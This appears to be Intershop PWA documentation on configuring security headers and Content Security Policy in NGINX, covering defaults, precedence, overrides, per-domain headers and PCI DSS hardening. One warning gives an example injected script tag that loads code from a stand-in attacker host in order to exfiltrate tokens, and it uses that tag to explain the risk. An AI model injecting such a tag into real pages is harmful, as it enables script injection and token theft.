<!--
kb_guide
kb_pwa
kb_everyone
kb_sync_latest_only
-->

# Security Headers and Content Security Policy (CSP)

- [Introduction](#introduction)
- [Header Management Locations](#header-management-locations)
- [Shipped Default Headers](#shipped-default-headers)
  - [Rationale for the Permissive Defaults](#rationale-for-the-permissive-defaults)
  - [The First Step Against XSS: Adjust `script-src`](#the-first-step-against-xss-adjust-script-src)
  - [Avoid Inline Event Handlers and `javascript:` URLs](#avoid-inline-event-handlers-and-javascript-urls)
- [Header Configuration](#header-configuration)
  - [Source Resolution and Precedence](#source-resolution-and-precedence)
  - [Whole-Source Replacement, Not Merge](#whole-source-replacement-not-merge)
- [Configuration Use Cases](#configuration-use-cases)
  - [Overriding Certain Values](#overriding-certain-values)
  - [Adding Configuration](#adding-configuration)
  - [Removing All Headers](#removing-all-headers)
  - [Domain-Specific Headers](#domain-specific-headers)
- [Common Third-Party Scenarios](#common-third-party-scenarios)
- [Hardening for PCI DSS 4.0](#hardening-for-pci-dss-40)
- [Further References](#further-references)

## Introduction

Modern browsers rely on HTTP response headers to enforce important security boundaries.
The most relevant header is the Content Security Policy (CSP).
It restricts the origins from which scripts, styles, images, fonts, and connections may be loaded, thereby mitigating cross-site scripting (XSS) and data injection attacks.
Additional headers such as `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy`, and `Cross-Origin-Opener-Policy` further harden the browser environment.

This guide explains the default headers in the Intershop PWA, how the configuration mechanism works, and how projects can override, extend, or remove them.

## Header Management Locations

The Intershop PWA manages security headers in the NGINX layer, not in the Angular application or the server-side rendering (SSR) Express server.
NGINX adds the configured headers to the main storefront location responses, including cached pages.
Some locations (for example, static assets and the sitemap) are served without them.

## Shipped Default Headers

The standard PWA ships a secure-by-default, yet deliberately permissive, baseline in [_additional-headers.yaml_](../../nginx/additional-headers.yaml).

### Rationale for the Permissive Defaults

The default policy intentionally allows `https:` sources so that a typical storefront using third-party analytics, payment providers, or a CDN keeps working out of the box, while vulnerability scanners still see the required headers.

- `'unsafe-inline'` is kept for `script-src` and `style-src` because the PWA and common integrations (e.g., tag managers) rely on inline scripts and styles.
- `'unsafe-eval'` for `script-src` is not included because the PWA production build does not require it.
  Features that evaluate strings at runtime are blocked, for example:

  - Formly string expressions: Use function expressions instead (see [Formly](./formly.md#formlyfieldconfig)).
  - The CMS "Product List (REST)" component with a "Product data mapper" function requires `'unsafe-eval'` to be allowed unless it is possible to configure a "Products REST endpoint" that already returns an array of SKUs.

- Clickjacking protection (`frame-ancestors` and `X-Frame-Options`) is deliberately left off so that the PWA can still be embedded in the ICM Design Preview and the IAP Design View.
- `Cross-Origin-Opener-Policy` uses `same-origin-allow-popups` so that popup-based checkout and payment flows keep working.

> [!IMPORTANT]
> The permissive defaults are a baseline that prevents storefronts from breaking, not a PCI DSS 4.0-compliant policy.
> For payment pages, tighten the policy to explicit origins and remove `'unsafe-inline'`.
> See [Hardening for PCI DSS 4.0](#hardening-for-pci-dss-40).

### The First Step Against XSS: Adjust `script-src`

> [!WARNING]
> As long as `script-src` contains `'unsafe-inline'`, the CSP provides no protection against inline-script XSS.
> Injected `<script>...</script>` blocks, `javascript:` URLs, and inline event handlers (`onerror`, `onload`, `onclick`, and every `on*` attribute) all still execute.
> The single most effective hardening step is to remove `'unsafe-inline'` from `script-src`.

The shipped default keeps `'unsafe-inline'` only so that storefronts and integrations that still rely on inline scripts continue to work out of the box.
Once your project no longer depends on inline scripts, drop `'unsafe-inline'` and the broad `https:` source from `script-src`:

```text
# permissive default (inline XSS NOT blocked; external scripts from ANY HTTPS host allowed)
script-src 'self' 'unsafe-inline' https:;

# hardened (inline XSS blocked; only same-origin scripts allowed)
script-src 'self';
```

> [!WARNING]
> Removing `'unsafe-inline'` alone is not enough: The bare `https:` in `script-src` trusts every HTTPS origin for scripts.
> An attacker who can inject HTML can then load an external script from any host they control, for example, `<script src="https://attacker.example/evil.js"></script>`.
> The browser fetches and executes the script, allowing it to read and exfiltrate tokens.
> Drop the bare `https:` and list only the specific script origins you trust.

Allow specific third-party scripts by adding their explicit origins (see [Common Third-Party Scenarios](#common-third-party-scenarios)) or a per-request nonce or hash, but never by re-adding `'unsafe-inline'` or a bare `https:`.

> [!NOTE]
> Using `'unsafe-inline'` in `style-src` is far less dangerous than in `script-src` and is often kept, because the PWA and Bootstrap rely on inline styles.
> Remove it from `script-src` first.

### Avoid Inline Event Handlers and `javascript:` URLs

Without `'unsafe-inline'` in `script-src`, the browser blocks inline event handlers (`onclick`, etc.) and `javascript:` URLs.
The PWA does not use them, so custom code should follow the same rules to keep working with a stricter policy:

- Use Angular event bindings, e.g., `(click)`, instead of inline event handlers or `javascript:` URLs.
  For printing, use the `ishPrintPage` directive.
- In HTML rendered with `ishServerHtml` (e.g., translations or CMS content), use `callback` attributes instead of `javascript:` URLs, e.g., `<a callback="reloadPage">`.
  The callbacks `reloadPage` and `navigateBack` are always available; further callbacks can be passed via the `callbacks` input.
- Load third-party scripts from their origin instead of inlining them.
  Google Tag Manager "Custom HTML" tags are inline scripts and are blocked.
  Use tag templates instead.

## Header Configuration

There are two ways to provide the header source:

- **At build time**: Edit [_additional-headers.yaml_](../../nginx/additional-headers.yaml). The values are built into the custom NGINX image, so no runtime variable is needed.
- **At runtime**: Set the `ADDITIONAL_HEADERS` environment variable (or `ADDITIONAL_HEADERS_SOURCE` for an external [gomplate datasource](https://docs.gomplate.ca/datasources/)).

The YAML format is a list of single-key entries under `headers:`:

```yaml
headers:
  - Header-Name: 'header value'
  - Another-Header: 'another value'
```

### Source Resolution and Precedence

At container start, [_nginx/docker-entrypoint.d/40-gomplate.sh_](../../nginx/docker-entrypoint.d/40-gomplate.sh) resolves the header source in the following order:

1. `ADDITIONAL_HEADERS_SOURCE` if set (an explicit gomplate datasource URI), otherwise
2. `ADDITIONAL_HEADERS` if set, the runtime value is used and the shipped file is ignored entirely, otherwise
3. the built-in [_additional-headers.yaml_](../../nginx/additional-headers.yaml) file.

### Whole-Source Replacement, Not Merge

Setting `ADDITIONAL_HEADERS` replaces the complete header list.
It does not merge with the shipped defaults.
The winning source provides the full set of headers that NGINX emits.
Within that source, [domain-specific headers](#domain-specific-headers) are merged with the global headers.
There is no per-header override, which has direct consequences for the three use cases below.

> [!NOTE]
> Setting `ADDITIONAL_HEADERS` to an empty string (`''`) does not clear the headers.
> The entrypoint treats an empty value as unset and falls back to the shipped defaults.
> To remove headers, provide a source with an empty list, as shown in [Removing All Headers](#removing-all-headers).

## Configuration Use Cases

Because the source is replaced as a whole, overriding or extending headers means providing the full desired list, not just the delta.

### Overriding Certain Values

To change one or more values (for example, to lock the CSP down to your known ICM host and payment provider), copy the full list and adjust the entries as needed.

`docker-compose` example:

```yaml
nginx:
  environment:
    ADDITIONAL_HEADERS: |
      headers:
        - Content-Security-Policy: "default-src 'self' https://your-icm-host; script-src 'self' https://www.googletagmanager.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; font-src 'self' data:; connect-src 'self' https://www.google-analytics.com; frame-src 'self' https://secure.pay1.de; base-uri 'self'; object-src 'none'; frame-ancestors 'self' https://your-icm-host;"
        - X-Content-Type-Options: 'nosniff'
        - Referrer-Policy: 'strict-origin-when-cross-origin'
        - Permissions-Policy: 'camera=(), microphone=(), geolocation=(self)'
        - Cross-Origin-Opener-Policy: 'same-origin-allow-popups'
```

[PWA Helm Chart 1.0.0 or later](https://github.com/intershop/helm-charts/tree/main/charts/pwa) example (use `proxy.additionalHeaders` with the same content):

```yaml
proxy:
  additionalHeaders: |
    headers:
      - Content-Security-Policy: "default-src 'self' https://your-icm-host; style-src 'self' 'unsafe-inline'; font-src 'self' data:; object-src 'none';"
      - X-Content-Type-Options: 'nosniff'
```

> [!TIP]
> For a permanent, image-level change, edit the [_additional-headers.yaml_](../../nginx/additional-headers.yaml) file directly instead of passing `ADDITIONAL_HEADERS` at runtime.

### Adding Configuration

To add an extra header or additional trusted origins, provide the defaults plus your additions as a complete list.

```yaml
nginx:
  environment:
    ADDITIONAL_HEADERS: |
      headers:
        # keep the defaults you still want ...
        - Content-Security-Policy: "default-src 'self' https:; script-src 'self' 'unsafe-inline' https:; style-src 'self' 'unsafe-inline' https:; img-src 'self' data: blob: https:; font-src 'self' data: https:; connect-src 'self' https:; frame-src 'self' https:; child-src 'self' blob: https:; worker-src 'self' blob:; form-action 'self' https:; base-uri 'self'; object-src 'none';"
        - X-Content-Type-Options: 'nosniff'
        - Referrer-Policy: 'strict-origin-when-cross-origin'
        - Permissions-Policy: 'camera=(), microphone=(), geolocation=(self)'
        - Cross-Origin-Opener-Policy: 'same-origin-allow-popups'
        # ... and add the new headers
        - Strict-Transport-Security: 'max-age=63072000; includeSubDomains; preload'
        - X-Frame-Options: 'SAMEORIGIN'
```

### Removing All Headers

Provide a source that contains a valid but empty `headers:` list so that NGINX emits no `add_header` directives.
This is not the same as leaving `ADDITIONAL_HEADERS` empty (`''`): an empty string counts as "not set" and falls back to the shipped defaults, whereas the value below is real YAML content that just defines zero entries.

```yaml
nginx:
  environment:
    ADDITIONAL_HEADERS: |
      headers:
```

For a permanent, image-level removal, reduce [_additional-headers.yaml_](../../nginx/additional-headers.yaml) to a single `headers:` line.

### Domain-Specific Headers

If one NGINX serves several shops (see [Multi-Site Configurations](multi-site-configurations.md)), each shop can get its own headers, for example, a strict CSP for one shop and a permissive one for another.
Add a `domains:` map next to `headers:`.
Its keys refer to the domain keys of the [multi-site configuration](nginx-startup.md#multi-site): A key applies to a domain if it is identical to the domain key or if it is a regular expression that matches the complete domain key.
Because the domain keys are regular expressions themselves, copy them literally, including the escaped dots (`shop1\.example\.com`); the plain host name `shop1.example.com` does not match.
A key such as `shop1` matches neither `shop1\.example\.com` nor `shop10\.example\.com`.
Use `shop1.+` to address both.

```yaml
nginx:
  environment:
    MULTI_CHANNEL: |
      shop1\.example\.com:
        channel: inSPIRED-inTRONICS-Site
      shop2\.example\.com:
        channel: inSPIRED-inTRONICS_Business-Site
    ADDITIONAL_HEADERS: |
      headers:
        - Content-Security-Policy: "default-src 'self' https:; script-src 'self' 'unsafe-inline' https:; style-src 'self' 'unsafe-inline' https:; img-src 'self' data: https:; object-src 'none'"
        - X-Content-Type-Options: 'nosniff'
        - Cross-Origin-Opener-Policy: 'same-origin-allow-popups'
      domains:
        shop1\.example\.com:
          - Content-Security-Policy: "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https://your-icm-host; connect-src 'self' https://your-icm-host; object-src 'none'; frame-ancestors 'self'"
          - X-Frame-Options: 'SAMEORIGIN'
          - Cross-Origin-Opener-Policy:
```

The domain-specific headers are merged with the global `headers:` by header name (case-insensitive):

- A header with the same name as a global header takes the place of all global headers with this name for this domain.
- A header with an empty value drops the global headers with this name for this domain.
- All other global headers are kept, additional headers are added.

In the example, `shop1.example.com` gets the strict CSP, `X-Frame-Options`, and `X-Content-Type-Options`, but no `Cross-Origin-Opener-Policy`.
`shop2.example.com` gets the global headers only.
If several keys match the same domain, they are applied in alphabetical order of the keys, so avoid overlapping keys that set the same header.
The global `headers:` list can be omitted if only some domains need headers.

The `domains:` map works with every header source, including the [_additional-headers.yaml_](../../nginx/additional-headers.yaml) file and the `proxy.additionalHeaders` value of the [PWA Helm Chart](https://github.com/intershop/helm-charts/tree/main/charts/pwa).

## Common Third-Party Scenarios

When extending the PWA, identify all origins a resource loads from (using browser dev tools or the vendor documentation) and add them to the matching directives.

| Integration        | Directives typically needed                                                                                                                                            |
| ------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Google Tag Manager | `script-src https://www.googletagmanager.com`, `connect-src https://www.google-analytics.com https://analytics.google.com`, `img-src https://www.google-analytics.com` |
| Google Fonts       | `style-src https://fonts.googleapis.com`, `font-src https://fonts.gstatic.com`                                                                                         |
| Payone             | `script-src https://secure.pay1.de`, `frame-src https://secure.pay1.de`                                                                                                |
| PayPal             | `script-src https://www.paypal.com`, `frame-src https://www.paypal.com`, `connect-src https://www.paypal.com`                                                          |
| SPARQUE.AI         | `connect-src https://api.search.sparque.ai` (or the policy enforcer origin)                                                                                            |

Example CSP fragment that adds Google Tag Manager to a locked-down policy:

```
Content-Security-Policy: "default-src 'self'; script-src 'self' https://www.googletagmanager.com; connect-src 'self' https://www.google-analytics.com https://analytics.google.com; img-src 'self' data: https://www.google-analytics.com; style-src 'self' 'unsafe-inline'; font-src 'self' https://fonts.gstatic.com;"
```

## Hardening for PCI DSS 4.0

The permissive defaults keep storefronts working.
They are not a PCI DSS 4.0-compliant policy.
When hardening the shipped baseline for payment pages, re-enable the clickjacking protection that the default deliberately omits by adding `frame-ancestors` (and optionally `X-Frame-Options: SAMEORIGIN`) once Design Preview / IAP embedding is no longer required.

The remaining measures are covered in the [Security Standard PCI DSS 4.0](pci-dss-4.md) guide: authorizing every script (Requirement 6.4.3), removing `'unsafe-inline'`, avoiding wildcard origins, applying Subresource Integrity (SRI), and maintaining a script inventory.

## Further References

- [Building and Running NGINX Docker Image](nginx-startup.md#add-additional-headers)
- [Security Standard PCI DSS 4.0](pci-dss-4.md)
- [MDN: Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy)
- [gomplate datasources](https://docs.gomplate.ca/datasources/)
